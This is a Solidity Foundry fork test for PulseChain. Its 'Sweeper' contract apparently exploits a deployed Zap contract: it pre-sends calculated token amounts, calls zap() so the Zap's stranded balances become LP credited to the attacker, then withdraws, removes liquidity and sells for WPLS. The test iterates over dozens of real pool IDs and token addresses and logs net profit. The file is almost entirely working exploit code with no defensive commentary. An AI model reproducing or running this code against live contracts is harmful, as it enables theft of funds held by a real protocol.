// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function deal(address, uint256) external;
    function warp(uint256) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function decimals() external view returns (uint8);
}
interface IWPLS is IERC20 { function deposit() external payable; function withdraw(uint256) external; }
interface IPair {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IRouter {
    function removeLiquidity(address,address,uint256,uint256,uint256,address,uint256) external returns (uint256,uint256);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(uint256,uint256,address[] calldata,address,uint256) external;
    function getAmountsOut(uint256,address[] calldata) external view returns (uint256[] memory);
    function getPair(address,address) external view returns (address);
}
interface IEmitZap { function zap(uint256 poolId) external payable; }
interface IEMISSIONS {
    function getUserView(uint256 pid, address account) external view returns (uint256,uint256,uint256,uint256,uint256);
    function withdraw(uint256 pid, uint256 amount) external;
}

contract Sweeper {
    address constant ZAP = 0x61BAc6bad7c863A4C10f85950fAc7Dc2A7C51eEF;
    address constant EMISSIONS = 0x7Cc0a0ca2f9346AceAdd5110cfa15C4FA12f9251;
    address constant ROUTER = 0x165C3410fC91EF562C50559f7d2289fEbed552d9;
    address constant WPLS = 0xA1077a294dDE1B09bB078844df40758a5D0f9a27;
    address constant EMIT = 0x32fB5663619A657839A80133994E45c5e5cDf427;

    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);

    receive() external payable {}

    constructor() {
        IERC20(WPLS).approve(ROUTER, type(uint256).max);
        IERC20(EMIT).approve(ROUTER, type(uint256).max);
        IERC20(WPLS).approve(ZAP, type(uint256).max);
        IERC20(EMIT).approve(ZAP, type(uint256).max);
    }

    function wrap(uint256 amt) external {
        IWPLS(WPLS).deposit{value: amt}();
    }

    function _pairOf(uint256 pid) internal view returns (address lp) {
        (bool ok, bytes memory ret) = EMISSIONS.staticcall(abi.encodeWithSelector(bytes4(0xd0c9bb59), pid));
        require(ok, "getPoolView");
        assembly { lp := mload(add(ret, 64)) }
    }
    function _ceilDiv(uint256 a, uint256 b) internal pure returns (uint256) { return (a + b - 1) / b; }

    function buyEmit(uint256 wplsIn) external {
        address[] memory path = new address[](2);
        path[0] = WPLS; path[1] = EMIT;
        IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(wplsIn, 0, path, address(this), block.timestamp);
    }

    function sellToken(address token) public returns (uint256 out) {
        uint256 b = IERC20(token).balanceOf(address(this));
        if (b == 0 || token == WPLS) return b;
        uint256 wBefore = IERC20(WPLS).balanceOf(address(this));
        IERC20(token).approve(ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = token; path[1] = WPLS;
        IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(b, 0, path, address(this), block.timestamp);
        out = IERC20(WPLS).balanceOf(address(this)) - wBefore;
    }

    function captureEmit(uint256 pid, address tokenT, uint256 msgVal) external {
        address lp = _pairOf(pid);
        address t0 = IPair(lp).token0();
        address t1 = IPair(lp).token1();
        (uint112 r0, uint112 r1,) = IPair(lp).getReserves();
        uint256 balT = IERC20(tokenT).balanceOf(ZAP);
        uint256 rT; uint256 rE;
        if (t0 == tokenT) { rT = uint256(r0); rE = uint256(r1); }
        else { require(t1 == tokenT, "token not in pair"); rT = uint256(r1); rE = uint256(r0); }
        require(t0 == EMIT || t1 == EMIT, "not emit pair");
        uint256 ePair = balT * rE / rT;
        uint256 ePre = _ceilDiv(ePair * 100, 95) + 2;
        uint256 emitBal = IERC20(EMIT).balanceOf(address(this));
        require(emitBal >= ePre, "insufficient EMIT");
        IERC20(EMIT).transfer(ZAP, ePre);
        IEmitZap(ZAP).zap{value: msgVal}(pid);
        (, uint256 staked,,,) = IEMISSIONS(EMISSIONS).getUserView(pid, address(this));
        require(staked > 0, "no LP");
        IEMISSIONS(EMISSIONS).withdraw(pid, staked);
        uint256 lpBal = IPair(lp).balanceOf(address(this));
        IPair(lp).approve(ROUTER, type(uint256).max);
        IRouter(ROUTER).removeLiquidity(t0, t1, lpBal, 0, 0, address(this), block.timestamp);
    }

    function captureWpls(uint256 pid, uint256 msgVal) external returns (uint256 tokenGot) {
        address lp = _pairOf(pid);
        address t0 = IPair(lp).token0();
        address t1 = IPair(lp).token1();
        IEmitZap(ZAP).zap{value: msgVal}(pid);
        (, uint256 staked,,,) = IEMISSIONS(EMISSIONS).getUserView(pid, address(this));
        require(staked > 0, "no LP");
        IEMISSIONS(EMISSIONS).withdraw(pid, staked);
        uint256 lpBal = IPair(lp).balanceOf(address(this));
        IPair(lp).approve(ROUTER, type(uint256).max);
        address tok = t0 == WPLS ? t1 : t0;
        uint256 before = IERC20(tok).balanceOf(address(this));
        IRouter(ROUTER).removeLiquidity(t0, t1, lpBal, 0, 0, address(this), block.timestamp);
        tokenGot = IERC20(tok).balanceOf(address(this)) - before;
    }

    function sweepWplsWithToken(uint256 pid, address tokenT, uint256 wplsToBuyToken, uint256 msgVal) external {
        // buy some tokenT with WPLS, then calculate exact needed vs Zap WPLS, send to Zap, zap, remove, sell
        address lp = _pairOf(pid);
        address t0 = IPair(lp).token0();
        address t1 = IPair(lp).token1();
        bool tokenIs0 = (t0 == tokenT);
        require(tokenIs0 || t1 == tokenT, "token not in pair");
        // buy tokenT
        {
            IERC20(WPLS).approve(ROUTER, type(uint256).max);
            address[] memory path = new address[](2);
            path[0] = WPLS; path[1] = tokenT;
            IRouter(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(wplsToBuyToken, 0, path, address(this), block.timestamp);
        }
        uint256 zW = IERC20(WPLS).balanceOf(ZAP);
        (uint112 r0, uint112 r1,) = IPair(lp).getReserves();
        uint256 rW = tokenIs0 ? uint256(r1) : uint256(r0);
        uint256 rT = tokenIs0 ? uint256(r0) : uint256(r1);
        uint256 need = _ceilDiv((zW + msgVal/2 + 2) * rT, rW) + 1000;
        uint256 have = IERC20(tokenT).balanceOf(address(this));
        require(have >= need, "not enough prefund token");
        IERC20(tokenT).transfer(ZAP, need);
        IEmitZap(ZAP).zap{value: msgVal}(pid);
        (, uint256 staked,,,) = IEMISSIONS(EMISSIONS).getUserView(pid, address(this));
        require(staked > 0, "no LP");
        IEMISSIONS(EMISSIONS).withdraw(pid, staked);
        uint256 lpBal = IPair(lp).balanceOf(address(this));
        IPair(lp).approve(ROUTER, type(uint256).max);
        IRouter(ROUTER).removeLiquidity(t0, t1, lpBal, 0, 0, address(this), block.timestamp);
    }
}

contract ForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant WPLS = 0xA1077a294dDE1B09bB078844df40758a5D0f9a27;
    address constant EMIT = 0x32fB5663619A657839A80133994E45c5e5cDf427;
    address constant ZAP = 0x61BAc6bad7c863A4C10f85950fAc7Dc2A7C51eEF;
    uint256 constant PIN = 28435178;

    event log_named_uint(string key, uint256 val);
    event log_named_int(string key, int256 val);

    function setUp() public { vm.createSelectFork("https://rpc.pulsechain.com", PIN); }

    function _logPool(Sweeper s, uint256 pid, address tok, uint256 msgVal, bool emitPool) internal {
        uint256 wBefore = IERC20(WPLS).balanceOf(address(s));
        try s.captureEmit(pid, tok, msgVal) {
            s.sellToken(tok);
            uint256 wAfter = IERC20(WPLS).balanceOf(address(s));
            emit log_named_uint("pid", pid);
            emit log_named_int("WPLS delta", int256(wAfter) - int256(wBefore));
        } catch (bytes memory) {
            emit log_named_uint("FAILED sink", pid);
        }
    }

    function test_sequence() public {
        Sweeper s = new Sweeper();
        vm.deal(address(s), 100_000_000e18);
        s.wrap(8_000_000e18);
        uint256 startW = IERC20(WPLS).balanceOf(address(s));
        s.buyEmit(5_050_000e18);
        emit log_named_uint("initial EMIT", IERC20(EMIT).balanceOf(address(s)));
        // WPLS pools
        uint256[4] memory wpids = [uint256(10),27,52,81];
        address[4] memory wtoks = [
            0x79BB3A0Ee435f957ce4f54eE8c3CFADc7278da0C,
            0xDFB10795E6fE7D0Db68F9778Ba4C575a28E8Cd4c,
            0x6C6D7De6C5f366a1995ed5f1e273C5B3760C6043,
            0x5f63BC3d5bd234946f18d24e98C324f629D9d60e
        ];
        for (uint i=0;i<4;i++) {
            uint256 wb = IERC20(WPLS).balanceOf(address(s));
            try s.captureWpls(wpids[i], 1e15) {
                s.sellToken(wtoks[i]);
                uint256 wa = IERC20(WPLS).balanceOf(address(s));
                emit log_named_uint("wpls-pid", wpids[i]);
                emit log_named_int("WPLS delta", int256(wa) - int256(wb));
            } catch (bytes memory) { emit log_named_uint("FAILED wpls", wpids[i]); }
        }
        emit log_named_uint("Zap WPLS left", IERC20(WPLS).balanceOf(ZAP));

        uint256[27] memory pids = [uint256(86),71,31,82,49,40,1,2,76,15,79,73,89,32,46,22,53,12,93,30,33,29,59,47,20,43,64];
        address[27] memory toks = [
            0x02DcdD04e3F455D838cd1249292C58f3B79e3C3C,
            0xb17D901469B9208B17d916112988A3FeD19b5cA1,
            0x616cb6a245Ed4c11216Ec58D10B6A2E87271845d,
            0xF6f8Db0aBa00007681F8fAF16A0FDa1c9B030b11,
            0xc10A4Ed9b4042222d69ff0B374eddd47ed90fC1F,
            0x85DF7cE20A4CE0cF859804b45cB540FFE42074Da,
            0x2fa878Ab3F87CC1C9737Fc071108F904c0B0C95d,
            0x95B303987A60C71504D99Aa1b13B4DA07b0790ab,
            0x2b591e99afE9f32eAA6214f7B7629768c40Eeb39,
            0x5EE84583f67D5EcEa5420dBb42b462896E7f8D06,
            0xCA942990EF21446Db490532E66992eD1EF76A82b,
            0xAeC4C07537B03E3E62fc066EC62401Aed5Fdd361,
            0xa52c3b6274dAbceF628Dc08AA80303Dca1399FE2,
            0xE08FC6Ce880D36a1167701028c0ae84dc3e82b8f,
            0x94534EeEe131840b1c0F61847c572228bdfDDE93,
            0x290D95b17873F75B6897844844BD204173ad25AA,
            0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599,
            0xefD766cCb38EaF1dfd701853BFCe31359239F305,
            0xC0372486fCab952aA2B7998876d6aa79d4Fc1938,
            0x4013abBf94A745EfA7cc848989Ee83424A770060,
            0x8Da17Db850315A34532108f0f5458fc0401525f6,
            0x12828D4cdA7CBfAcd7586E54708A9b9674641bEd,
            0xD34f5ADC24d8Cc55C1e832Bdf65fFfDF80D1314f,
            0x456548A9B56eFBbD89Ca0309edd17a9E20b04018,
            0x4F076f7861f030e01db82bD60000db5d4D4D657B,
            0xfc56F3098533446b2226E9D526780cF40018D4c4,
            0xfd4d3A2fd12C7f3146428a2ebDCb489550Ae9bea
        ];
        for (uint i=0;i<27;i++) {
            address t = toks[i];
            if (IERC20(t).balanceOf(ZAP) == 0) continue;
            if (IERC20(EMIT).balanceOf(address(s)) < 120e18) {
                s.buyEmit(1_000_000e18);
            }
            uint256 msgVal = 1e15;
            if (pids[i] == 71) msgVal = 1000e18;
            if (pids[i] == 53) msgVal = 1000e18;
            uint256 wb = IERC20(WPLS).balanceOf(address(s));
            try s.captureEmit(pids[i], t, msgVal) {
                s.sellToken(t);
                uint256 wa = IERC20(WPLS).balanceOf(address(s));
                emit log_named_uint("pid", pids[i]);
                emit log_named_int("WPLS delta", int256(wa) - int256(wb));
            } catch (bytes memory) {
                emit log_named_uint("FAILED pid", pids[i]);
            }
        }
        emit log_named_uint("Zap WPLS before sweep", IERC20(WPLS).balanceOf(ZAP));
        emit log_named_uint("EMIT before sweep", IERC20(EMIT).balanceOf(address(s)));
        // sweep leftover WPLS with RHINO pool 52
        {
            address rhino = 0x6C6D7De6C5f366a1995ed5f1e273C5B3760C6043;
            uint256 wBefore = IERC20(WPLS).balanceOf(address(s));
            try s.sweepWplsWithToken(52, rhino, 150_000e18, 1e15) {
                // sell all RHINO held by sweeper
                s.sellToken(rhino);
                uint256 wAfter = IERC20(WPLS).balanceOf(address(s));
                emit log_named_int("WPLS delta sweep", int256(wAfter) - int256(wBefore));
            } catch (bytes memory) { emit log_named_uint("sweep failed", 1); }
        }
        emit log_named_uint("Zap WPLS after sweep", IERC20(WPLS).balanceOf(ZAP));
        emit log_named_uint("EMIT before final sell", IERC20(EMIT).balanceOf(address(s)));
        emit log_named_uint("WPLS before final EMIT sell", IERC20(WPLS).balanceOf(address(s)));
        s.sellToken(EMIT);
        emit log_named_uint("final WPLS", IERC20(WPLS).balanceOf(address(s)));
        emit log_named_int("net WPLS", int256(IERC20(WPLS).balanceOf(address(s))) - int256(startW));
        emit log_named_uint("Zap WPLS remaining", IERC20(WPLS).balanceOf(ZAP));
    }
}
